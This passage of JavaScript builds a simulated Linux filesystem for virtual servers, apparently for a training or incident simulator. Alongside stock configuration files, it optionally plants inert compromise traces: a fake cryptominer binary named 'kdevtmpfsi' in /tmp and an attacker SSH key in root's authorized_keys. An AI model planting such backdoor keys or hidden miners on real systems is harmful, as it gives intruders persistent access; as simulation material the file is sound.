      const o = { '.X11-unix': D(() => (mn ? { kdevtmpfsi: F(['\u007fELF\u0002\u0001\u0001\u0003'], { bin: true, mode: 'rwxr-xr-x', size: 2453096, mtime: mn.openedAt }) } : {}), { mode: 'rwxrwxrwt', mtime: mn ? mn.openedAt : boot }), '.ICE-unix': D({}, { mode: 'rwxrwxrwt', mtime: boot }), '.font-unix': D({}, { mode: 'rwxrwxrwt', mtime: boot }) };
      o['systemd-private-' + hex('sp1' + dev.id + boot, 32) + '-' + (rhel ? 'chronyd' : 'systemd-timesyncd') + '.service-' + T.code('x' + boot, 6)] = D({}, { mode: 'rwx------', mtime: boot });
      if (id === 'ubuntu') o['snap-private-tmp'] = D({}, { mode: 'rwx------', mtime: boot });
      return o;
    };

    const runDir = () => {
      const o = {
        libvirt: D({ qemu: D(() => { const r = {}; for (const c of vmList) if (vms().state(state, c) !== 'shut off') r[vms().name(state, c) + '.pid'] = F([String(2200 + hash(c.id) % 900)]); return r; }), 'libvirt-sock': F([], { dev: 's', size: 0, mode: 'rw-rw----', group: 'libvirt' }) }, { mtime: boot }),
        'sshd.pid': F(['1104'], { mtime: boot }),
        systemd: D({}, { mtime: boot }),
        user: D({ 0: D({}, { mode: 'rwx------', mtime: now }) }),
        lock: D({}, { mode: 'rwxrwxrwt', mtime: boot }),
        utmp: F(['\u0002'], { bin: true, size: 1536, group: 'utmp', mode: 'rw-rw-r--', mtime: now }),
      };
      if (!rhel && pend.length) {
        o['reboot-required'] = F(['*** System restart required ***'], { mtime: now });
        o['reboot-required.pkgs'] = F(pend.filter((a) => DCT.data.security.advisories[a.kind].reboot).map((a) => DCT.data.security.advisories[a.kind].pkg).concat(pend.some((a) => DCT.data.security.advisories[a.kind].reboot) ? [] : ['linux-base']), { mtime: now });
      }
      return o;
    };

    // /etc
    const sshKeys = (k) => cfg(['ssh-' + k + ' AAAA' + T.code('hk' + k + dev.id, k === 'ed25519' ? 68 : 360, 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/') + ' root@' + host]);
    const etcDir = () => {
      const net = netConfig(env, id);
      const o = {
        hostname: cfg([host], { mtime: P }),
        hosts: cfg(() => etcHosts(env, id)),
        'os-release': L('../usr/lib/os-release'),
        'machine-id': cfg([hex('mid' + dev.id, 32)], { mode: 'r--r--r--' }),
        fstab: cfg(() => fstab(dev, id)),
        passwd: cfg(PASSWD[id]),
        group: cfg(GROUPS[id]),
        shadow: cfg(PASSWD[id].map((l) => { const n = l.split(':')[0]; return n + ':' + (n === 'ops' ? '$y$j9T$' + T.code('salt' + dev.id, 22, 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789./') + '$' + T.code('hash' + dev.id, 43, 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789./') : n === 'root' && rhel ? '!!' : '*') + ':19963:0:99999:7:::'; }), { mode: rhel ? '---------' : 'rw-r-----', group: rhel ? 'root' : 'shadow' }),
        sudoers: cfg(rhel ? ['## Sudoers allows particular users to run various commands as', '## the root user, without needing the root password.', '', 'Defaults   !visiblepw', 'Defaults    always_set_home', 'Defaults    match_group_by_gid', 'Defaults    env_reset', '', 'root    ALL=(ALL)       ALL', '', '## Allows people in group wheel to run all commands', '%wheel  ALL=(ALL)       ALL', '', '#includedir /etc/sudoers.d'] : ['#', '# This file MUST be edited with the \'visudo\' command as root.', '#', 'Defaults\tenv_reset', 'Defaults\tmail_badpass', 'Defaults\tsecure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin"', 'Defaults\tuse_pty', '', '# User privilege specification', 'root\tALL=(ALL:ALL) ALL', '', '# Allow members of group sudo to execute any command', '%sudo\tALL=(ALL:ALL) ALL', '', '@includedir /etc/sudoers.d'], { mode: 'r--r-----' }),
        'sudoers.d': D({ README: cfg(['#', '# The default /etc/sudoers file created on installation of the', '# sudo  package now includes the directive:', '#', '# \t@includedir /etc/sudoers.d']) }, { mode: 'rwxr-x---' }),
        shells: cfg(['# /etc/shells: valid login shells', '/bin/sh', '/usr/bin/sh', '/bin/bash', '/usr/bin/bash'].concat(rhel ? [] : ['/bin/rbash', '/usr/bin/rbash', '/usr/bin/dash'])),
        timezone: rhel ? null : cfg(['America/Sao_Paulo']),
        localtime: L('/usr/share/zoneinfo/America/Sao_Paulo'),
        'resolv.conf': id === 'ubuntu' ? L('../run/systemd/resolve/stub-resolv.conf') : cfg(rhel ? ['# Generated by NetworkManager', 'search dc.local', 'nameserver 1.1.1.1', 'nameserver 8.8.8.8'] : ['domain dc.local', 'search dc.local', 'nameserver 1.1.1.1', 'nameserver 8.8.8.8'], { mtime: boot }),
        ssh: D({
          sshd_config: cfg(['', '# This is the sshd server system-wide configuration file.  See', '# sshd_config(5) for more information.', '', '# This sshd was compiled with PATH=/usr/local/bin:/usr/bin:/bin:/usr/games', '', '# The strategy used for options in the default sshd_config shipped with', '# OpenSSH is to specify options with their default value where', '# possible, but leave them commented.  Uncommented options override the', '# default value.', '', 'Include /etc/ssh/sshd_config.d/*.conf', '', '#Port 22', '#AddressFamily any', '#ListenAddress 0.0.0.0', '#ListenAddress ::', '', '#HostKey /etc/ssh/ssh_host_rsa_key', '#HostKey /etc/ssh/ssh_host_ecdsa_key', '#HostKey /etc/ssh/ssh_host_ed25519_key', '', '# Logging', '#SyslogFacility AUTH', '#LogLevel INFO', '', '# Authentication:', '', '#LoginGraceTime 2m', '#PermitRootLogin prohibit-password', '#StrictModes yes', '#MaxAuthTries 6', '#MaxSessions 10', '', '#PubkeyAuthentication yes', '', '# Expect .ssh/authorized_keys2 to be disregarded by default in future.', '#AuthorizedKeysFile\t.ssh/authorized_keys .ssh/authorized_keys2', '', '# To disable tunneled clear text passwords, change to no here!', '#PasswordAuthentication yes', '#PermitEmptyPasswords no', '', 'KbdInteractiveAuthentication no', '', 'UsePAM yes', '', '#AllowAgentForwarding yes', '#AllowTcpForwarding yes', '#GatewayPorts no', 'X11Forwarding yes', '#X11DisplayOffset 10', '#X11UseLocalhost yes', '#PermitTTY yes', 'PrintMotd no', '#PrintLastLog yes', '#TCPKeepAlive yes', '#PermitUserEnvironment no', '#Compression delayed', '#ClientAliveInterval 0', '#ClientAliveCountMax 3', '#UseDNS no', '#PidFile /run/sshd.pid', '#MaxStartups 10:30:100', '#PermitTunnel no', '#ChrootDirectory none', '#VersionAddendum none', '', '# no default banner path', '#Banner none', '', '# Allow client to pass locale and color environment variables', 'AcceptEnv LANG LC_* COLORTERM NO_COLOR', '', '# override default of no subsystems', 'Subsystem\tsftp\t' + (rhel ? '/usr/libexec/openssh/sftp-server' : '/usr/lib/openssh/sftp-server')]),
          'sshd_config.d': D(rhel ? { '50-redhat.conf': cfg(['# This system is following system-wide crypto policy. The changes to', '# crypto properties (Ciphers, MACs, ...) will not have any effect in', '# this or following included files. To override some configuration option,', '# write it before this block or include it before this file.', '# Please, see manual pages for update-crypto-policies(8) and sshd_config(5).', 'Include /etc/crypto-policies/back-ends/opensshserver.config', '', 'SyslogFacility AUTHPRIV', 'ChallengeResponseAuthentication no', 'GSSAPIAuthentication yes', 'GSSAPICleanupCredentials no', 'UsePAM yes', 'X11Forwarding yes', 'PrintMotd no']) } : {}),
          ssh_config: cfg(['# This is the ssh client system-wide configuration file.  See', '# ssh_config(5) for more information.', '', 'Include /etc/ssh/ssh_config.d/*.conf', '', 'Host *', '    SendEnv LANG LC_*', '    HashKnownHosts yes', '    GSSAPIAuthentication yes']),
          'ssh_host_ed25519_key': cfg(['-----BEGIN OPENSSH PRIVATE KEY-----', '(chave privada do host)', '-----END OPENSSH PRIVATE KEY-----'], { mode: 'rw-------' }),
          'ssh_host_ed25519_key.pub': sshKeys('ed25519'),
          'ssh_host_rsa_key': cfg(['-----BEGIN OPENSSH PRIVATE KEY-----', '(chave privada do host)', '-----END OPENSSH PRIVATE KEY-----'], { mode: 'rw-------' }),
          'ssh_host_rsa_key.pub': sshKeys('rsa'),
          moduli: cfg(['# Time Type Tests Tries Size Generator Modulus'], { size: 577140 }),
        }),
        crontab: cfg(['# /etc/crontab: system-wide crontab', '# Unlike any other crontab you don\'t have to run the `crontab\'', '# command to install the new version when you edit this file', '# and files in /etc/cron.d. These files also have username fields,', '# that none of the other crontabs do.', '', 'SHELL=/bin/sh', 'PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin', '', '# Example of job definition:', '# .---------------- minute (0 - 59)', '# |  .------------- hour (0 - 23)', '# |  |  .---------- day of month (1 - 31)', '# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...', '# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat', '# |  |  |  |  |', '# *  *  *  *  * user-name command to be executed', rhel ? '' : '17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly', rhel ? '' : '25 6\t* * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }', rhel ? '' : '47 6\t* * 7\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }', rhel ? '' : '52 6\t1 * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }', '#']),
        'cron.d': D(rhel ? { '0hourly': cfg(['# Run the hourly jobs', 'SHELL=/bin/bash', 'PATH=/sbin:/bin:/usr/sbin:/usr/bin', 'MAILTO=root', '01 * * * * root run-parts /etc/cron.hourly']) } : { e2scrub_all: cfg(['30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron', '10 3 * * * root test -e /run/systemd/system || SERVICE_MODE=1 /sbin/e2scrub_all -A -r']) }),
        'cron.daily': D(rhel ? {} : { 'apt-compat': exe({ size: 1478 }), dpkg: exe({ size: 123 }), logrotate: exe({ size: 377 }), 'man-db': exe({ size: 1395 }) }),
        'cron.hourly': D({}),
        'logrotate.conf': cfg(['# see "man logrotate" for details', '', '# global options do not affect preceding include directives', '', '# rotate log files weekly', 'weekly', '', '# keep 4 weeks worth of backlogs', 'rotate 4', '', '# create new (empty) log files after rotating old ones', 'create', '', '# use date as a suffix of the rotated file', '#dateext', '', '# uncomment this if you want your log files compressed', '#compress', '', '# packages drop log rotation information into this directory', 'include /etc/logrotate.d']),
        'logrotate.d': D({ 'rsyslog': cfg(['/var/log/syslog', '/var/log/mail.log', '/var/log/kern.log', '/var/log/auth.log', '{', '\trotate 4', '\tweekly', '\tmissingok', '\tnotifempty', '\tcompress', '\tdelaycompress', '\tsharedscripts', '\tpostrotate', '\t\t/usr/lib/rsyslog/rsyslog-rotate', '\tendscript', '}']), libvirtd: cfg(['/var/log/libvirt/libvirtd.log {', '        weekly', '        missingok', '        rotate 4', '        compress', '        delaycompress', '        copytruncate', '        minsize 100k', '}']) }),
        systemd: D({ 'journald.conf': cfg(['#  This file is part of systemd.', '#', '# Entries in this file show the compile time defaults. Local configuration', '# should be created by either modifying this file (or a copy of it placed in', '# /etc/ if the original file is shipped in /usr/), or by creating "drop-ins" in', '# the /etc/systemd/journald.conf.d/ directory. The latter is generally', '# recommended. Defaults can be restored by simply deleting the main', '# configuration file and all drop-ins located in /etc/.', '#', '# See journald.conf(5) for details.', '', '[Journal]', '#Storage=auto', '#Compress=yes', '#Seal=yes', '#SplitMode=uid', '#SyncIntervalSec=5m', '#RateLimitIntervalSec=30s', '#RateLimitBurst=10000', '#SystemMaxUse=', '#SystemKeepFree=', '#SystemMaxFileSize=', '#SystemMaxFiles=100', '#MaxRetentionSec=', '#MaxFileSec=1month', '#ForwardToSyslog=no']), system: D({ 'multi-user.target.wants': D({ 'libvirtd.service': L('/usr/lib/systemd/system/libvirtd.service'), [rhel ? 'sshd.service' : 'ssh.service']: L('/usr/lib/systemd/system/' + (rhel ? 'sshd' : 'ssh') + '.service') }) }), 'timesyncd.conf': rhel ? null : cfg(['[Time]', '#NTP=', '#FallbackNTP=ntp.ubuntu.com', '#RootDistanceMaxSec=5']) }),
        libvirt: D({ qemu: D(qemuEtc, { mode: 'rwx------' }), 'libvirtd.conf': cfg(['# Master libvirt daemon configuration file', '#', '', '#################################################################', '#', '# Network connectivity controls', '#', '', '#listen_tls = 0', '#listen_tcp = 1', '#unix_sock_group = "libvirt"', '#unix_sock_rw_perms = "0770"', '#auth_unix_rw = "polkit"']), 'qemu.conf': cfg(['# Master configuration file for the QEMU driver.', '# All settings described here are optional - if omitted, sensible', '# defaults are used.', '', '#user = "' + qUser + '"', '#group = "' + (rhel ? 'qemu' : 'kvm') + '"', '#security_driver = "' + (rhel ? 'selinux' : 'apparmor') + '"'], { mode: 'rw-------' }) }),
        default: rhel ? null : D({ grub: cfg(['# If you change this file, run \'update-grub\' afterwards to update', '# /boot/grub/grub.cfg.', '', 'GRUB_DEFAULT=0', 'GRUB_TIMEOUT_STYLE=hidden', 'GRUB_TIMEOUT=0', 'GRUB_DISTRIBUTOR=`( . /etc/os-release; echo ${NAME:-' + (id === 'debian' ? 'Debian' : 'Ubuntu') + '} ) 2>/dev/null || echo ' + (id === 'debian' ? 'Debian' : 'Ubuntu') + '`', 'GRUB_CMDLINE_LINUX_DEFAULT=""', 'GRUB_CMDLINE_LINUX="console=tty0 console=ttyS1,115200n8"']), locale: cfg(['LANG=en_US.UTF-8']) }),
        'sysctl.conf': cfg(['#', '# /etc/sysctl.conf - Configuration file for setting system variables', '# See /etc/sysctl.d/ for additional system variables.', '# See sysctl.conf (5) for information.', '#', '', '#kernel.domainname = example.com', '', '# Uncomment the following to stop low-level messages on console', '#kernel.printk = 3 4 1 3', '', '# Uncomment the next line to enable packet forwarding for IPv4', '#net.ipv4.ip_forward=1']),
        'sysctl.d': D({ '99-sysctl.conf': L('../sysctl.conf') }),
        motd: rhel ? cfg([]) : null,
        issue: cfg(rhel ? ['\\S', 'Kernel \\r on an \\m', ''] : id === 'debian' ? ['Debian GNU/Linux 12 \\n \\l', ''] : ['Ubuntu 24.04.1 LTS \\n \\l', '']),
        'issue.net': cfg([rhel ? '\\S' : id === 'debian' ? 'Debian GNU/Linux 12' : 'Ubuntu 24.04.1 LTS']),
        profile: cfg(['# /etc/profile: system-wide .profile file for the Bourne shell (sh(1))', '# and Bourne compatible shells (bash(1), ksh(1), ash(1), ...).', '', 'if [ "${PS1-}" ]; then', '  if [ "${BASH-}" ] && [ "$BASH" != "/bin/sh" ]; then', '    # The file bash.bashrc already sets the default PS1.', '    # PS1=\'\\h:\\w\\$ \'', '    if [ -f /etc/bash.bashrc ]; then', '      . /etc/bash.bashrc', '    fi', '  fi', 'fi']),
        'ld.so.conf': cfg(['include /etc/ld.so.conf.d/*.conf']),
        'nsswitch.conf': cfg(['passwd:         files systemd', 'group:          files systemd', 'shadow:         files systemd', 'hosts:          files ' + (id === 'ubuntu' ? 'resolve [!UNAVAIL=return] ' : '') + 'dns', 'networks:       files', 'protocols:      db files', 'services:       db files']),
        services: cfg(['# Network services, Internet style', 'tcpmux\t\t1/tcp', 'echo\t\t7/tcp', 'ftp\t\t21/tcp', 'ssh\t\t22/tcp\t\t\t\t# SSH Remote Login Protocol', 'telnet\t\t23/tcp', 'smtp\t\t25/tcp\t\tmail', 'domain\t\t53/tcp\t\t\t\t# Domain Name Server', 'domain\t\t53/udp', 'http\t\t80/tcp\t\twww\t\t# WorldWideWeb HTTP', 'ntp\t\t123/udp\t\t\t\t# Network Time Protocol', 'https\t\t443/tcp\t\t\t\t# http protocol over TLS/SSL', 'libvirt\t\t16509/tcp']),
        environment: cfg(['PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin' + (id === 'ubuntu' ? ':/usr/games:/usr/local/games:/snap/bin' : '') + '"']),
      };
      if (id === 'ubuntu') {
        Object.assign(o, {
          netplan: D({ [net.name]: cfg(net.lines, { mode: 'rw-------', mtime: [2024, 8, 27, 16, 58] }) }),
          'lsb-release': cfg(['DISTRIB_ID=Ubuntu', 'DISTRIB_RELEASE=24.04', 'DISTRIB_CODENAME=noble', 'DISTRIB_DESCRIPTION="Ubuntu 24.04.1 LTS"']),
          'debian_version': cfg(['trixie/sid']),
          apt: D({ 'sources.list': cfg(['# Ubuntu sources have moved to /etc/apt/sources.list.d/ubuntu.sources']), 'sources.list.d': D({ 'ubuntu.sources': cfg(['Types: deb', 'URIs: http://br.archive.ubuntu.com/ubuntu/', 'Suites: noble noble-updates noble-backports', 'Components: main restricted universe multiverse', 'Signed-By: /usr/share/keyrings/ubuntu-archive-keyring.gpg', '', 'Types: deb', 'URIs: http://security.ubuntu.com/ubuntu/', 'Suites: noble-security', 'Components: main restricted universe multiverse', 'Signed-By: /usr/share/keyrings/ubuntu-archive-keyring.gpg']) }), 'apt.conf.d': D({ '20auto-upgrades': cfg(['APT::Periodic::Update-Package-Lists "1";', 'APT::Periodic::Unattended-Upgrade "1";']), '50unattended-upgrades': cfg(['// Automatically upgrade packages from these (origin:archive) pairs', 'Unattended-Upgrade::Allowed-Origins {', '\t"${distro_id}:${distro_codename}";', '\t"${distro_id}:${distro_codename}-security";', '\t"${distro_id}ESMApps:${distro_codename}-apps-security";', '\t"${distro_id}ESM:${distro_codename}-infra-security";', '};']) }), 'trusted.gpg.d': D({}) }),
          'update-motd.d': D({ '00-header': exe({ size: 1220 }), '10-help-text': exe({ size: 1151 }), '50-landscape-sysinfo': L('/usr/share/landscape/landscape-sysinfo.wrapper'), '91-release-upgrade': exe({ size: 379 }), '98-reboot-required': exe({ size: 129 }) }),
          'cloud': D({ 'cloud.cfg': cfg(['# The top level settings are used as module', '# and base configuration.', 'users:', '   - default', 'disable_root: true']) }),
        });
      } else if (id === 'debian') {
        Object.assign(o, {
          network: D({ [net.name]: cfg(net.lines, { mtime: [2024, 8, 31, 9, 40] }), 'interfaces.d': D({}) }),
          'debian_version': cfg(['12.7']),
          apt: D({ 'sources.list': cfg(['deb http://deb.debian.org/debian/ bookworm main non-free-firmware', 'deb-src http://deb.debian.org/debian/ bookworm main non-free-firmware', '', 'deb http://security.debian.org/debian-security bookworm-security main non-free-firmware', 'deb-src http://security.debian.org/debian-security bookworm-security main non-free-firmware', '', '# bookworm-updates, to get updates before a point release is made;', '# see https://www.debian.org/doc/manuals/debian-reference/ch02.en.html#_updates_and_backports', 'deb http://deb.debian.org/debian/ bookworm-updates main non-free-firmware', 'deb-src http://deb.debian.org/debian/ bookworm-updates main non-free-firmware']), 'sources.list.d': D({}), 'apt.conf.d': D({ '00CDMountPoint': cfg(['Acquire::cdrom {', '  mount "/media/cdrom";', '};']) }), 'trusted.gpg.d': D({}) }),
          motd: cfg(['', 'The programs included with the Debian GNU/Linux system are free software;', 'the exact distribution terms for each program are described in the', 'individual files in /usr/share/doc/*/copyright.', '', 'Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent', 'permitted by applicable law.']),
        });
      } else {
        Object.assign(o, {
          NetworkManager: D({ 'NetworkManager.conf': cfg(['# Configuration file for NetworkManager.', '#', '# See "man 5 NetworkManager.conf" for details.', '[main]', '#plugins=keyfile,ifcfg-rh']), 'system-connections': D({ [net.name]: cfg(net.lines, { mode: 'rw-------', mtime: [2024, 4, 18, 11, 25] }), 'bond0.nmconnection': cfg(['[connection]', 'id=bond0', 'uuid=' + LX().uuid('nm-bond0' + dev.id), 'type=bond', 'interface-name=bond0', 'controller=br0', 'port-type=bridge', '', '[bond]', 'miimon=100', 'mode=active-backup'], { mode: 'rw-------' }) }, { mode: 'rwxr-xr-x' }) }),
          'redhat-release': cfg(['Red Hat Enterprise Linux release 9.4 (Plow)']),
          'system-release': L('redhat-release'),
          'yum.repos.d': D({ 'redhat.repo': cfg(['#', '# Certificate-Based Repositories', '# Managed by (rhsm) subscription-manager', '#', '# *** This file is auto-generated.  Changes made here will be over-written. ***', '# *** Use "subscription-manager repo-override --help" if you wish to make changes. ***', '#', '', '[rhel-9-for-x86_64-baseos-rpms]', 'name = Red Hat Enterprise Linux 9 for x86_64 - BaseOS (RPMs)', 'baseurl = https://cdn.redhat.com/content/dist/rhel9/$releasever/x86_64/baseos/os', 'enabled = 1', 'gpgcheck = 1', 'gpgkey = file:///etc/pki/rpm-gpg/RPM-GPG-KEY-redhat-release', '', '[rhel-9-for-x86_64-appstream-rpms]', 'name = Red Hat Enterprise Linux 9 for x86_64 - AppStream (RPMs)', 'baseurl = https://cdn.redhat.com/content/dist/rhel9/$releasever/x86_64/appstream/os', 'enabled = 1', 'gpgcheck = 1'], { mode: 'rw-r--r--', mtime: now - 5 }) }),
          dnf: D({ 'dnf.conf': cfg(['[main]', 'gpgcheck=1', 'installonly_limit=3', 'clean_requirements_on_remove=True', 'best=True', 'skip_if_unavailable=False']) }),
          selinux: D({ config: cfg(['', '# This file controls the state of SELinux on the system.', '# SELINUX= can take one of these three values:', '#     enforcing - SELinux security policy is enforced.', '#     permissive - SELinux prints warnings instead of enforcing.', '#     disabled - No SELinux policy is loaded.', '# See also:', '# https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/using_selinux/changing-selinux-states-and-modes_using-selinux#changing-selinux-modes-at-boot-time_changing-selinux-states-and-modes', '#', 'SELINUX=enforcing', '# SELINUXTYPE= can take one of these three values:', '#     targeted - Targeted processes are protected,', '#     minimum - Modification of targeted policy. Only selected processes are protected.', '#     mls - Multi Level Security protection.', 'SELINUXTYPE=targeted']) }),
          firewalld: D({ 'firewalld.conf': cfg(['# firewalld config file', '', '# default zone', 'DefaultZone=public']), zones: D({}) }),
          'chrony.conf': cfg(['# Use public servers from the pool.ntp.org project.', 'pool 2.rhel.pool.ntp.org iburst', '', '# Record the rate at which the system clock gains/losses time.', 'driftfile /var/lib/chrony/drift', '', 'makestep 1.0 3', 'rtcsync', 'keyfile /etc/chrony.keys', 'ntsdumpdir /var/lib/chrony', 'leapsectz right/UTC', 'logdir /var/log/chrony']),
          'crypto-policies': D({ config: cfg(['DEFAULT']) }),
          pki: D({ 'rpm-gpg': D({ 'RPM-GPG-KEY-redhat-release': cfg(['-----BEGIN PGP PUBLIC KEY BLOCK-----', '', 'mQINBErgSTsBEACh2A4b0O9t+vzC9VrVtL1AKvUWi9OPCjkvR7Xd8DtJxeeMZ5eF', '-----END PGP PUBLIC KEY BLOCK-----']) }) }),
          'sysconfig': D({ network: cfg(['# Created by anaconda']), selinux: L('../selinux/config') }),
        });
      }
      if (extraPkgs(dev).includes('vim') || id === 'ubuntu') o.vim = D({ vimrc: cfg(['" All system-wide defaults are set in $VIMRUNTIME/defaults.vim (see', '" :help defaults.vim) as well as in $VIMRUNTIME/debian.vim.', 'runtime! debian.vim', 'syntax on']) });
      return o;
    };

    // /root
    const rootHome = () => {
      const hist = ['virsh list --all', 'df -h', 'journalctl -p err -b', rhel ? 'dnf check-update' : 'apt update', rhel ? 'dnf upgrade -y' : 'apt list --upgradable', 'ip -br a', 'systemctl status libvirtd', 'free -h', 'uptime', 'exit'];
      const keys = ['ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI' + T.code('noc', 43, 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/') + ' noc@noc-jump01'];
      if (mn) keys.push('ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC' + T.code('atk' + dev.id, 120, 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/') + ' x@x');
      return {
        '.bashrc': cfg(rhel ? ['# .bashrc', '', '# User specific aliases and functions', '', "alias rm='rm -i'", "alias cp='cp -i'", "alias mv='mv -i'", '', '# Source global definitions', 'if [ -f /etc/bashrc ]; then', '\t. /etc/bashrc', 'fi'] : ['# ~/.bashrc: executed by bash(1) for non-login shells.', '', '# Note: PS1 and umask are already set in /etc/profile. You should not', '# need this unless you want different defaults for root.', "# PS1='${debian_chroot:+($debian_chroot)}\\h:\\w\\$ '", '# umask 022', '', '# You may uncomment the following lines if you want `ls\' to be colorized:', "export LS_OPTIONS='--color=auto'", 'eval "$(dircolors)"', "alias ls='ls $LS_OPTIONS'", "alias ll='ls $LS_OPTIONS -l'", "alias l='ls $LS_OPTIONS -lA'", '#', '# Some more alias to avoid making mistakes:', "# alias rm='rm -i'", "# alias cp='cp -i'", "# alias mv='mv -i'"], { mtime: P }),
        '.profile': rhel ? null : cfg(['# ~/.profile: executed by Bourne-compatible login shells.', '', 'if [ "$BASH" ]; then', '  if [ -f ~/.bashrc ]; then', '    . ~/.bashrc', '  fi', 'fi', '', 'mesg n 2> /dev/null || true'], { mtime: P }),
        '.bash_profile': rhel ? cfg(['# .bash_profile', '', '# Get the aliases and functions', 'if [ -f ~/.bashrc ]; then', '\t. ~/.bashrc', 'fi', '', '# User specific environment and startup programs']) : null,
        '.bash_history': F(() => hist.concat(env.session.history.slice(-40)), { mode: 'rw-------', mtime: now }),
        '.ssh': D({ authorized_keys: F(keys, { mode: 'rw-------', mtime: mn ? mn.openedAt : P }), known_hosts: F(['|1|' + T.code('kh' + dev.id, 28, 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/') + '= ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI' + T.code('khk', 43, 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/')], { mode: 'rw-------', mtime: now - 3 }) }, { mode: 'rwx------', mtime: P }),
        '.cache': D({ motd: id === 'ubuntu' ? F(['legal'], { mode: 'rw-r--r--' }) : null }, { mode: 'rwx------', mtime: P }),
        '.lesshst': F([".less-history-file:"], { mode: 'rw-------', mtime: now - 30 }),
        snap: id === 'ubuntu' ? D({}, { mode: 'rwxr-xr-x', mtime: P }) : null,
      };
    };

    const usrDir = () => ({
      bin: D(binDir, { du: 0.9 * GB }),
      sbin: D(sbinDir, { du: 0.3 * GB }),
      lib: D({
        'os-release': cfg(C.release),
        systemd: D({ system: D(() => { const r = {}; for (const s of serviceList(id)) r[s.unit] = cfg(['[Unit]', 'Description=' + s.desc, '', '[Service]', 'ExecStart=' + s.exec, '', '[Install]', 'WantedBy=multi-user.target']); return r; }) }),
        modules: D({ [C.kernel]: D({ kernel: D({}) }) }),
        'x86_64-linux-gnu': rhel ? null : D({}),
      }, { du: 3.1 * GB }),
      lib64: rhel ? D({}, { du: 0.2 * GB }) : null,
      libexec: rhel ? D({ 'qemu-kvm': exe({ size: 21364872 }) }) : null,
      local: D({ bin: D({}), sbin: D({}), lib: D({}), share: D({}), src: D({}), etc: D({}), games: D({}), include: D({}) }, { du: 0 }),
      share: D({
        zoneinfo: D({ America: D({ Sao_Paulo: F(['TZif2'], { bin: true, size: 1444 }) }), UTC: F(['TZif2'], { bin: true, size: 114 }) }),
        doc: D({ systemd: D({ 'README.logs': cfg(['You are looking for the traditional text log files in /var/log, and they are', 'gone?', '', 'Here\'s an explanation on what\'s going on:', '', 'You are running a systemd-based OS where traditional syslog has been replaced', 'with the Journal. The journal stores the same (and more) information as classic', 'syslog. To make use of the journal and access the collected log data simply', 'invoke "journalctl", which will output the logs in the identical text-based', 'format the syslog files in /var/log used to be. For further details, please', 'refer to journalctl(1).']) }) }),
        man: D({}),
      }, { du: 1.4 * GB }),
      include: D({}, { du: 0.05 * GB }),
      src: D(rhel ? { kernels: D({}) } : { ['linux-headers-' + C.kernel]: D({}) }, { du: 0.12 * GB }),
      games: rhel ? null : D({}),
    });

    const varDir = () => ({
      log: D(logDir, { mode: rhel ? 'rwxr-xr-x' : 'rwxrwxr-x', group: rhel ? 'root' : 'syslog', mtime: now }),
      lib: D({
        libvirt: D({ images: D(imagesDir, { mode: 'rwx--x--x', mtime: now }), qemu: D({}, { owner: qUser, mode: 'rwxr-x--x', mtime: boot }), dnsmasq: rhel ? null : D({}), boot: D({}), 'swtpm': null }, { mtime: boot }),
        apt: rhel ? null : D({ lists: D({}, { du: 0.12 * GB }) }),
        dpkg: rhel ? null : D({ status: cfg(['Package: adduser', 'Status: install ok installed', 'Priority: important'], { size: 2391044 }) }, { du: 0.06 * GB }),
        rpm: rhel ? D({}, { du: 0.09 * GB }) : null,
        dnf: rhel ? D({}, { du: 0.03 * GB }) : null,
        systemd: D({}), polkit: D({}),
        snapd: id === 'ubuntu' ? D({}, { du: 0.45 * GB }) : null,
      }, { mtime: now }),
      cache: D({ apt: rhel ? null : D({ archives: D({ partial: D({}), lock: F([]) }) }, { du: 0.31 * GB }), dnf: rhel ? D({}, { du: 0.29 * GB }) : null, man: D({}), ldconfig: D({}) }, { mtime: now - 4 }),
      spool: D({ cron: D(spoolCron, { mtime: mn ? mn.openedAt : P }), mail: D({}), rsyslog: id === 'debian' ? null : D({}) }),
      tmp: D({}, { mode: 'rwxrwxrwt', mtime: boot }),
      backups: rhel ? null : D({ 'dpkg.status.0': F(['Package: adduser'], { size: 2391044 }), 'apt.extended_states.0': F([''], { size: 30211 }) }),
      mail: D({}), opt: D({}), local: D({}), crash: D({}, { mode: 'rwxrwsrwt' }),
      run: L('/run'), lock: L('/run/lock'),
      www: rhel ? null : null,
    });

    const bootDir = () => {
      const k = C.kernel;
